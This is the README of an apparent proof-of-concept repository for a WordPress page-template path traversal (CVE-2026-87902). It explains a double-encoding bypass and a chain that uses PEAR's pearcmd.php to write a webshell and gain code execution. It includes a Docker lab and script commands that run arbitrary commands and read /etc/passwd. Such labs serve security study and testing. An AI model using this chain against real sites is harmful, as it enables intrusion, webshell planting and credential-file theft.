# CVE-2026-87902 — WordPress Page-Template Path Traversal → LFI → RCE

## Overview

**CVE-2026-87902** is an unauthenticated path traversal vulnerability in WordPress's
page-template resolution. By injecting double-encoded traversal sequences into the
`pagename` parameter, an attacker escapes the theme directory and includes arbitrary
local `.php` files — turning a Local File Inclusion (LFI) into full Remote Code
Execution (RCE).

| | Vulnerable | Fixed |
|---|---|---|
| **WordPress** | 7.0.2 | 7.1.2 |
| **Port** | 8081 | 8082 |

## Exploit Chain (Gadget Chain)

```
Path Traversal → LFI includes pearcmd.php → PEAR writes webshell → RCE
```

### Stage 1 — File Write via PEAR

The traversal makes the template loader include `pearcmd.php` (a legitimate PHP
file shipped with PEAR). The raw query string is parsed as CLI arguments
(`register_argc_argv=On`), so `config-create` serializes attacker-controlled PHP
code into a writable `.php` file.

### Stage 2 — Code Execution

A second request fetches the written PHP file directly. The embedded payload
executes with the privileges of the web-server account (`www-data`).

## Prerequisites

| Prerequisite | Why |
|---|---|
| PEAR installed (`pearcmd.php`) | File-write gadget via `config-create` |
| `register_argc_argv = On` (web SAPI) | Query string parsed as CLI args for PEAR |
| `page-templates/` dir in active theme | Traversal anchor (`page-templates/../../../...`) |
| At least one published page | Template resolution trigger |

## Quick Start

```bash
# 1. Start the lab
docker compose up -d

# 2. Install WordPress on both (via browser or curl)
#    http://localhost:8081/wp-admin/install.php
#    http://localhost:8082/wp-admin/install.php

# 3. Run the exploit — RCE on vulnerable version
python3 script_github.py --url http://localhost:8081 --mode rce --cmd "whoami"
python3 script_github.py --url http://localhost:8081 --mode rce --cmd "id"
python3 script_github.py --url http://localhost:8081 --mode rce --cmd "cat /flag"

# 4. Read arbitrary files — LFI
python3 script_github.py --url http://localhost:8081 --mode read --read /flag
python3 script_github.py --url http://localhost:8081 --mode read --read /etc/passwd

# 5. Prove the fix — same exploit fails on 7.1.2
python3 script_github.py --url http://localhost:8082 --mode rce --cmd "whoami"
```

## Script Usage

```
python3 script_github.py [OPTIONS]

Options:
  --url URL          WordPress base URL (default: http://127.0.0.1:8081)
  -m, --mode         read | rce (default: read)
  -c, --cmd CMD      Command to execute in RCE mode (default: id)
  --read FILE        File to read in read mode (default: /flag)
  --depth N          Traversal depth (default: auto-detect)
  -v, --verbose      Show detailed HTTP requests/responses
```

## Project Structure

```
├── compose.yaml        # Docker lab (vulnerable 8081 + fixed 8082)
├── script_github.py    # Exploit PoC (LFI + RCE)
└── README.md           # This file
```

## Double-Encoding Bypass

WordPress sanitizes the `pagename` parameter, but the traversal uses
double-encoded sequences:

| Raw | Single-encoded | Double-encoded |
|---|---|---|
| `/` | `%2F` | `%252F` |
| `.` | `%2E` | `%252E` |

PHP decodes the form body once. WordPress sees `%2F`/`%2E` and leaves them alone.
Later, `get_page_template()` decodes them again — revealing the traversal path.

## For Authorized Security Testing Only

This tool is provided for educational purposes and authorized security testing.
Do not use against systems you do not own or have explicit permission to test.

## Author

M2CYSEC Team — Advanced Security Presentation
